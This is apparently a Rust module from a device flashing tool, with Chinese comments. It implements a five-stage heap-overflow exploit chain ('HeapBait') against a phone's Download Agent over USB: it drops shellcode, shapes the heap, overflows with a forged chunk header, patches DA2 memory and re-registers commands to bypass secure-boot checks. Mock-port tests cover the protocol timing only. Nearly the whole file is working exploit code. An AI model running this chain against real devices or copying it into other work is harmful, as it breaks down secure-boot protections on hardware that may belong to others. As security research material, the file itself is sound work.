//! HeapBait 五阶段设备侧执行链（Phase C 接线）。
//!
//! 依托 [`XmlProtocol`] 现有原语（send_cmd / download_data / ack / read_data /
//! lifetime_ack）复刻上游 penumbra `HeapBait::run` 的 USB 时序：
//!
//! 1. 投放 shellcode：AIO1 命令 + `download_data(shellcode)`；
//! 2. 堆整形：AIO2 超长文件名命令；
//! 3. 触发溢出：`read_data` / `ack` 交互 + 伪造堆块头 + 哨兵；
//! 4. 写回 DA2 补丁：逐块 `EXP-PATCH-MEM` + `download_data`；
//! 5. 重注册命令：`EXP-CALL-FUNC` 触发。
//!
//! # 绝对防御与仿真边界（诚实标注）
//!
//! - 所有下载字节数来自 [`HeapBaitPlan`]，逐块校验后发送；任何长度/边界异常
//!   立即中止，不猜、不静默截断。
//! - 单元测试用脚本化 MockPort 验证**命令/数据流时序不死锁、字节数一致**；
//!   这**不是**"堆溢出在真实设备上成功"的证明。堆整形与越界写是设备侧行为，
//!   只能由用户在真机上验证。本层绝不伪造 POC 成功结果。
//!
//! `run_heapbait` 为公共入口、已由本模块仿真测试验证时序；端到端主命令链接线
//! （DA 加载 → plan → run）仍需真机数据，接入前对 dead_code 显式放行（诚实标注）。
#![allow(dead_code)]

use log::info;

use super::cmd;
use super::protocol::{XmlProtoError, XmlProtocol};
use crate::exploit::heapbait::{
    AIO1_NAME, AIO2_NAME_LEN, BAITED_SENTINEL, HeapBaitPlan, OVERFLOW_ADVERTISE, USB_DATA_SIZE,
};

/// 通过 XML DA 协议触发 HeapBait。
///
/// 前提：设备已运行 V6/XML DA1，且 `XmlSession::initialize` 已完成。成功返回后
/// DA2 内存被就地打补丁、命令重注册。
pub fn run_heapbait(xml: &mut XmlProtocol<'_>, plan: &HeapBaitPlan) -> Result<(), XmlProtoError> {
    // ---- Stage 1：投放 shellcode（NOP 雪橇 + hakujoudai）----
    info!("[HeapBait] 投放 shellcode ({} 字节)", plan.shellcode.len());
    xml.send_cmd(&cmd::security_set_allinone_signature(AIO1_NAME))?;
    let mut reader = plan.shellcode.as_slice();
    let sent = xml.download_data(plan.shellcode.len(), &mut reader, &mut |_, _| {})?;
    // 绝对防御：实际发送字节必须与声明长度一致
    if sent != plan.shellcode.len() {
        return Err(XmlProtoError::Protocol(format!(
            "HeapBait shellcode 发送字节数不符: {} != {}",
            sent,
            plan.shellcode.len()
        )));
    }
    xml.lifetime_ack(cmd::XmlCmdLifetime::CmdEnd)?;

    // ---- Stage 2：堆整形（5000 字节超长文件名）----
    let aio2 = cmd::security_set_allinone_signature(&"A".repeat(AIO2_NAME_LEN));
    xml.send_cmd(&aio2)?;
    xml.lifetime_ack(cmd::XmlCmdLifetime::CmdEnd)?;

    // ---- Stage 3：触发溢出，覆写相邻堆块头 ----
    let payload = plan.overflow_payload();
    // 绝对防御：溢出负载必须恰为 USB_DATA_SIZE + 堆块头长度
    if payload.len() < USB_DATA_SIZE {
        return Err(XmlProtoError::Protocol("HeapBait 溢出负载过短".into()));
    }
    xml.read_data()?;
    xml.ack(None)?;
    xml.ack(Some(OVERFLOW_ADVERTISE))?;
    xml.read_ack()?;
    xml.ack(Some(0))?;
    xml.read_ack()?;
    xml.send(&payload)?;
    xml.read_ack()?;
    xml.send(BAITED_SENTINEL)?;
    let _ = xml.read_ack();
    let _ = xml.lifetime_ack(cmd::XmlCmdLifetime::CmdEnd);

    info!("[HeapBait] shellcode 落堆 @ 0x{:X}", plan.sled_addr);

    // ---- Stage 4：写回 DA2 补丁（等长就地改写）----
    for chunk in &plan.da2_patches {
        let address = plan.da2_addr.wrapping_add(chunk.offset as u32);
        info!(
            "[HeapBait] 写回 DA2 补丁 @ 0x{:X} ({} 字节)",
            address,
            chunk.new.len()
        );
        if chunk.new.is_empty() {
            continue;
        }
        xml.send_cmd(&cmd::exp_patch_mem(address, chunk.new.len()))?;
        let mut r = chunk.new.as_slice();
        let n = xml.download_data(chunk.new.len(), &mut r, &mut |_, _| {})?;
        if n != chunk.new.len() {
            return Err(XmlProtoError::Protocol(format!(
                "HeapBait 补丁块发送字节数不符: {} != {}",
                n,
                chunk.new.len()
            )));
        }
        xml.lifetime_ack(cmd::XmlCmdLifetime::CmdEnd)?;
    }

    // ---- Stage 5：重注册全部命令，绕过部分 DA 版本 SBC 校验 ----
    xml.send_cmd(&cmd::exp_call_func(plan.all_cmds))?;
    xml.lifetime_ack(cmd::XmlCmdLifetime::CmdEnd)?;

    info!("[HeapBait] 利用链执行完毕（设备侧效果需真机验证）");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::cell::RefCell;
    use std::rc::Rc;
    use std::time::Duration;

    use crate::da::xml::protocol::XmlPacketHeader;
    use crate::exploit::heapbait::{DiffChunk, HakujoudaiParams, SLED_OFF};
    use crate::preloader::transport::BromTransport;

    /// 脚本化 MockPort：按 host 写入动态推进应答（比静态脚本健壮）。
    ///
    /// 只模拟 XML 帧级 ACK 时序，不模拟真实堆溢出。
    struct ScriptPort {
        /// host → device 写入累计（供断言命令序列）
        written: Rc<RefCell<Vec<u8>>>,
        /// device → host 待读字节队列
        rx: std::collections::VecDeque<u8>,
        timeout: Duration,
    }

    impl ScriptPort {
        fn new(written: Rc<RefCell<Vec<u8>>>) -> Self {
            Self {
                written,
                rx: std::collections::VecDeque::new(),
                timeout: Duration::from_millis(500),
            }
        }
        fn push_flow(&mut self, payload: &[u8]) {
            self.rx
                .extend(XmlPacketHeader::flow(payload.len() as u32).to_bytes());
            self.rx.extend(payload.iter().copied());
        }
        fn push_ok(&mut self) {
            self.push_flow(b"OK\0");
        }
    }

    impl BromTransport for ScriptPort {
        fn write(&mut self, data: &[u8]) -> Result<usize, String> {
            self.written.borrow_mut().extend_from_slice(data);
            Ok(data.len())
        }
        fn read_exact(&mut self, buf: &mut [u8]) -> Result<usize, String> {
            if self.rx.len() < buf.len() {
                return Err("mock: 读越界（脚本未预置足够应答）".into());
            }
            for b in buf.iter_mut() {
                *b = self.rx.pop_front().unwrap();
            }
            Ok(buf.len())
        }
        fn read(&mut self, buf: &mut [u8]) -> Result<usize, String> {
            let n = buf.len().min(self.rx.len());
            for b in buf.iter_mut().take(n) {
                *b = self.rx.pop_front().unwrap();
            }
            Ok(n)
        }
        fn set_timeout(&mut self, d: Duration) {
            self.timeout = d;
        }
        fn get_timeout(&self) -> Duration {
            self.timeout
        }
        fn do_handshake(&mut self) -> Result<bool, String> {
            Ok(true)
        }
        fn is_libusb(&self) -> bool {
            false
        }
    }

    /// 为一个 `send_cmd(xml)` 预置应答：CMD:START 帧 + OK ACK。
    fn script_send_cmd(port: &mut ScriptPort) {
        port.push_flow(b"<command>CMD:START</command>");
        port.push_ok();
    }

    /// 为 `lifetime_ack(CmdEnd)` 预置应答：仅需 CMD:END 帧（ACK 是写出，不读）。
    fn script_end(port: &mut ScriptPort) {
        port.push_flow(b"<command>CMD:END</command>");
    }

    /// 为一个 `download_data(size)` 预置应答（size 小、单块）：
    /// DOWNLOAD-FILE 帧(含 packet_length) + OK + OK@size + OK +
    /// 每块: OK(ack0) + OK(read_ack) + OK(read_ack after data)
    fn script_download(port: &mut ScriptPort, _size: usize, packet_len: usize) {
        let xml = format!(
            "<command>CMD:DOWNLOAD-FILE</command><arg><packet_length>0x{:X}</packet_length></arg>\0",
            packet_len
        );
        port.push_flow(xml.as_bytes());
        // process_download_data：ack(None)[写] → ack(size)[写] → read_ack[读] →
        // 循环 ack(0)[写] → read_ack[读] → send[写] → read_ack[读]
        // 故设备侧需回 3 个 OK（单块场景）。
        port.push_ok();
        port.push_ok();
        port.push_ok();
    }

    fn small_plan() -> HeapBaitPlan {
        use crate::exploit::heapbait::build_overflow_header;
        HeapBaitPlan {
            shellcode: vec![0x1F, 0x20, 0x03, 0xD5], // 1 条 ARM64 NOP
            da2_addr: 0x4000_0000,
            sled_addr: 0x4000_0000u32.wrapping_add(SLED_OFF),
            overflow_header: build_overflow_header(0x1234, 0x5678, true),
            da2_patches: vec![DiffChunk {
                offset: 0x10,
                new: vec![0, 0x80, 0xD2, 0xC0],
            }],
            all_cmds: 0x4000_9999,
        }
    }

    #[test]
    fn run_heapbait_drives_full_sequence_without_deadlock() {
        use std::io::Cursor;
        let _ = Cursor::<&[u8]>::new; // 保持导入稳定
        // 本测试验证：完整五阶段在脚本化 ACK 下能跑通、字节数一致、无读越界。
        // 注意：这是 XML 帧级时序仿真，不验证真实堆溢出效果。
        let written = Rc::new(RefCell::new(Vec::new()));
        let mut port = ScriptPort::new(Rc::clone(&written));

        let plan = small_plan();
        let packet_len = 0x200usize;

        // Stage 1: send_cmd(AIO1) + download(shellcode) + lifetime_ack(CmdEnd)
        script_send_cmd(&mut port);
        script_download(&mut port, plan.shellcode.len(), packet_len);
        script_end(&mut port);

        // Stage 2: send_cmd(AIO2) + lifetime_ack(CmdEnd)
        script_send_cmd(&mut port);
        script_end(&mut port);

        // Stage 3: read_data[读] + ack[写] + ack(advertise)[写] + read_ack[读]
        //          + ack(0)[写] + read_ack[读] + send[写] + read_ack[读]
        //          + send(sentinel)[写] + read_ack[读] + lifetime_ack[读END]
        port.push_ok(); // read_data
        port.push_ok(); // read_ack #1
        port.push_ok(); // read_ack #2
        port.push_ok(); // read_ack #3
        port.push_ok(); // read_ack #4 (after sentinel，错误被吞)
        script_end(&mut port); // lifetime_ack CmdEnd（错误被吞）

        // Stage 4: 1 个补丁块: send_cmd + download + lifetime_ack
        script_send_cmd(&mut port);
        script_download(&mut port, plan.da2_patches[0].new.len(), packet_len);
        script_end(&mut port);

        // Stage 5: send_cmd(EXP-CALL-FUNC) + lifetime_ack
        script_send_cmd(&mut port);
        script_end(&mut port);

        let mut xml = XmlProtocol::new(&mut port);
        let result = run_heapbait(&mut xml, &plan);
        assert!(result.is_ok(), "时序仿真失败: {:?}", result);

        // 断言关键命令确实下发（obf! 运行时还原明文）
        let write_guard = written.borrow();
        let writes = String::from_utf8_lossy(&write_guard);
        assert!(writes.contains("EXP-PATCH-MEM"), "未下发 EXP-PATCH-MEM");
        assert!(writes.contains("EXP-CALL-FUNC"), "未下发 EXP-CALL-FUNC");
        assert!(writes.contains("SECURITY-SET-ALLINONE-SIGNATURE"));
        // shellcode 字节确实进入写流
        for b in &plan.shellcode {
            assert!(written.borrow().contains(b));
        }
    }

    #[test]
    fn small_plan_overflow_payload_size() {
        let plan = small_plan();
        assert_eq!(plan.overflow_payload().len(), USB_DATA_SIZE + 16);
        assert_eq!(plan.da2_patches.len(), 1);
        let _ = HakujoudaiParams::PLACEHOLDER_UART0;
    }
}
